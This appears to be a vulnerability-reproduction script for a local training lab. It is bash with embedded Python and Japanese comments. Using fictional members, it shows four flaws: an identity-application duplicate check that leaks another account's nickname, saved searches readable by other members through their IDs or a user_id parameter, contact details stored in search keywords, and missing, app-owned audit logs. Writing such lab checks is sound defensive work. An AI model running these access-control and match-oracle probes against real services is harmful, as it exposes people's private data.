#!/usr/bin/env bash
# 修正前の main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 氏名・生年月日の総当たりはしない。架空の会員による1回ずつの操作（会員C・Dの申請、会員Aによる会員Bの検索条件の読み出し）で確かめる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-49260}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if isinstance(d, dict) and d.get("service")=="jusnity-identity-dedupe-lab" and d.get("seed")=="dedupe-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-identity-dedupe-lab did not become ready on ${BASE_URL} (another service on this port?). Run 'docker compose up -d --build' first." >&2
  exit 1
fi

audit_before="$(docker compose exec -T db psql -U postgres -d lab_board -t -A -c "SELECT count(*) FROM security_audit_logs;" 2>/dev/null || true)"
if ! [[ "$audit_before" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read security_audit_logs (got '${audit_before}')" >&2
  exit 1
fi

echo "=== [1]-[3] Layer 1-3 through the HTTP API ==="
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        sys.exit(f"FAIL: connection error on {method} {path}: {e}")
    try:
        return st, json.loads(raw) if raw else None
    except ValueError:
        return st, raw


def text(obj):
    return obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False)


def login(login_id, password):
    st, b = call("POST", "/api/login", payload={"login_id": login_id, "password": password})
    if st != 200 or not isinstance(b, dict) or not b.get("token"):
        sys.exit(f"FAIL: login as {login_id} failed (HTTP {st})")
    return b["token"]


def me(token):
    st, b = call("GET", "/api/me", token)
    if st != 200 or not isinstance(b, dict):
        sys.exit(f"FAIL: GET /api/me failed (HTTP {st})")
    return b


tok_a = login("member_a", "demo-pass-member-a")
tok_b = login("member_b", "demo-pass-member-b")
tok_c = login("member_c", "demo-pass-member-c")
tok_d = login("member_d", "demo-pass-member-d")
me_b = me(tok_b)

print("--- [1] Layer 1: the identity application answers the duplicate check to the applicant ---")
# 会員C（会員Bと同じ人の2つめのアカウント）が、自分の氏名・生年月日で1回だけ申請する
st_c, body_c = call("POST", "/api/identity/applications", tok_c, {"full_name": "山田 花子", "birth_date": "1990-04-01"})
if me_b["nickname"] not in text(body_c):
    sys.exit(f"FAIL: expected the response to member C to contain another account's nickname, got HTTP {st_c} {text(body_c)}")
print(f"REPRODUCED Layer 1: one application by member C (own name and birth date) -> HTTP {st_c}, "
      f"response contains another account's nickname '{me_b['nickname']}'")
# 一致しない申請（会員Dが自分の氏名・生年月日で申請）と応答が違う（一致したかどうか自体が分かる）
st_d, body_d = call("POST", "/api/identity/applications", tok_d, {"full_name": "高橋 三郎", "birth_date": "1995-07-07"})
if not (200 <= st_d < 300) or (st_d == st_c and body_d == body_c):
    sys.exit(f"FAIL: expected a different answer for a non-matching application, got HTTP {st_d} {text(body_d)}")
print(f"REPRODUCED Layer 1: non-matching application by member D -> HTTP {st_d} {text(body_d)} "
      f"(differs from HTTP {st_c}, so a match itself is observable)")

print("--- [2] Layer 2: a logged-in member reads another member's saved search ---")
st, own_b = call("GET", "/api/saved-searches", tok_b)
if st != 200 or not isinstance(own_b, dict) or not own_b.get("saved_searches"):
    sys.exit(f"FAIL: member B could not list own saved searches (HTTP {st})")
target = own_b["saved_searches"][0]
# 会員Aが、会員Bの保存した検索条件を1件、1回の要求で読む
st, got = call("GET", f"/api/saved-searches/{target['id']}", tok_a)
if st != 200 or not isinstance(got, dict) or got.get("keyword") != target["keyword"]:
    sys.exit(f"FAIL: expected member A to read member B's saved search id={target['id']}, got HTTP {st} {text(got)}")
print(f"REPRODUCED Layer 2: member A read member B's saved search id={target['id']} "
      f"(keyword: '{got['keyword']}', prefecture: {got.get('prefecture')})")
st, lst = call("GET", f"/api/saved-searches?user_id={me_b['id']}", tok_a)
if st != 200 or target["keyword"] not in text(lst):
    sys.exit(f"FAIL: expected member A to list member B's saved searches with user_id, got HTTP {st}")
print(f"REPRODUCED Layer 2: member A listed {len(lst['saved_searches'])} saved searches of member B with ?user_id={me_b['id']}")

print("--- [3] Layer 3: contact details typed into the keyword field are stored as they are ---")
kw = "学習机 連絡先 090-0000-0009 まで"
st, created = call("POST", "/api/saved-searches", tok_a, {"keyword": kw, "prefecture": "東京都"})
if st != 201 or not isinstance(created, dict) or created.get("keyword") != kw:
    sys.exit(f"FAIL: expected a keyword with a (fictional) phone number to be stored, got HTTP {st} {text(created)}")
print(f"REPRODUCED Layer 3: keyword with a fictional phone number was stored as id={created['id']}")
PY

echo "=== [4] Layer 4: nothing is recorded in the audit log, and the app role owns the log table ==="
audit_after="$(docker compose exec -T db psql -U postgres -d lab_board -t -A -c "SELECT count(*) FROM security_audit_logs;" 2>/dev/null || true)"
if [[ "$audit_after" != "$audit_before" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (before=${audit_before}, after=${audit_after})" >&2
  exit 1
fi
owner="$(docker compose exec -T db psql -U postgres -d lab_board -t -A -c "SELECT pg_get_userbyid(relowner) FROM pg_class WHERE oid = 'public.security_audit_logs'::regclass;" 2>/dev/null || true)"
if [[ "$owner" != "board_app" ]]; then
  echo "FAIL: expected security_audit_logs to be owned by the app role board_app, got '${owner}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: 2 identity applications, 2 saved-search reads by another member and 1 contact keyword -> new audit rows = 0; the app role owns (and can rewrite) the log table"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
